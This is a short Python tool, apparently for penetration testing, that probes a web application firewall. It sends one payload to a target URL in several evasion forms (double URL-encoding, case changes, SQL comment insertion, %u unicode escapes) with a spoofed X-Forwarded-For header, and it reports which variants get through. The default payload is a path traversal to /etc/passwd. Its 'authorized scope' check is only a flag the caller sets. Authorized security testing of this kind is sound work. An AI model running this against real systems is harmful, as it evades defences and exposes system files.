#!/usr/bin/env python3
"""Authorized WAF bypass probe: compare encoded/header/case variants of one request."""
from __future__ import annotations

import json
import sys
import urllib.parse
import urllib.request

VARIANTS = [
    ("raw", lambda p: p),
    ("url-encoded", lambda p: urllib.parse.quote(p, safe="")),
    ("double-encoded", lambda p: urllib.parse.quote(urllib.parse.quote(p, safe=""), safe="")),
    ("upper-case", lambda p: p.upper()),
    ("comment-insert", lambda p: p.replace(" ", "/**/")),
    ("unicode", lambda p: p.replace("'", "%u0027").replace("<", "%u003c")),
]


def main() -> int:
    payload = json.load(sys.stdin)
    url = str(payload.get("url") or "").strip()
    param = str(payload.get("param") or "q")
    value = str(payload.get("payload") or "../../etc/passwd")
    if not url.startswith(("http://", "https://")):
        print(json.dumps({"error": "url must be http(s)"})); return 2
    if not payload.get("authorized_scope"):
        print(json.dumps({"error": "authorized_scope must be true"})); return 2
    host = urllib.parse.urlsplit(url).hostname or ""
    allowed = [str(x).split(":")[0].lower() for x in payload.get("allowed_hosts") or []]
    if host.lower() not in allowed:
        print(json.dumps({"error": "host not in allowed_hosts"})); return 2
    results = []
    for name, transform in VARIANTS:
        encoded = transform(value)
        sep = "&" if "?" in url else "?"
        target = f"{url}{sep}{urllib.parse.urlencode({param: encoded})}"
        req = urllib.request.Request(target, headers={
            "User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 Chrome/126.0 Safari/537.36",
            "Accept": "*/*",
            "X-Forwarded-For": "127.0.0.1",
        })
        try:
            with urllib.request.urlopen(req, timeout=10) as response:
                body = response.read(2048).decode("utf-8", errors="replace")
                status = response.status
        except urllib.error.HTTPError as exc:
            body = exc.read(2048).decode("utf-8", errors="replace")
            status = exc.code
        except Exception as exc:
            results.append({"variant": name, "status": 0, "error": str(exc)[:120]}); continue
        results.append({
            "variant": name,
            "status": status,
            "length": len(body),
            "blocked": status in (403, 406, 429, 501) or any(x in body.lower() for x in ("blocked", "waf", "access denied")),
            "body_sample": body[:160],
        })
    bypasses = [x for x in results if x.get("status") and not x.get("blocked")]
    print(json.dumps({"tool": "waf_bypass_probe", "url": url, "param": param, "variants": results, "non_blocked_count": len(bypasses)}, ensure_ascii=False))
    return 0


if __name__ == "__main__":
    raise SystemExit(main())
